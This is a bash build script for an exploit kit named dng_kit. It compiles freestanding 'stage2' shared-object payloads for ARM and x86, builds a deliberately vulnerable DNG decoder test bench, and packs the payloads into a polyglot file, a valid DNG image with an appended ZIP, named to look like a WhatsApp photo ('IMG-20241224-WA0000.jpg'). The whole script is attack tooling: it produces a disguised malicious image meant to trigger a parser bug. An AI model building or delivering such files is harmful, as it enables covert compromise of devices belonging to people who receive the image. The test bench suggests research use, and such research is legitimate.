#!/usr/bin/env bash
# rebuild everything in dng_kit from scratch
set -euo pipefail
cd "$(dirname "$0")"
mkdir -p build

# stage2: freestanding shared objects (no libc, no DT_NEEDED)
zig cc -target aarch64-linux-musl -nostdlib -shared -fPIC -O2 \
    -o build/libstage.so native/stage2.c
zig cc -target x86_64-linux-musl -nostdlib -shared -fPIC -O2 \
    -o build/libstage_x86_64.so native/stage2.c

# test bench (safe walker + intentionally vulnerable decoder)
gcc -O2 -o build/dng_parser harness/dng_parser.c
gcc -O0 -g -fsanitize=address -o build/dng_parser_asan harness/dng_parser.c
gcc -O2 -o build/loader harness/loader.c -ldl

# demo polyglot (valid DNG + appended ZIP, named .jpg)
python3 build_polyglot.py \
    --so build/libstage.so \
    --add "lib/x86_64/libstage.so=build/libstage_x86_64.so" \
    --add "assets/payload.json=assets/payload.json" \
    --opcodes 2048 \
    --out "IMG-20241224-WA0000.jpg"

python3 dng_inspect.py "IMG-20241224-WA0000.jpg"
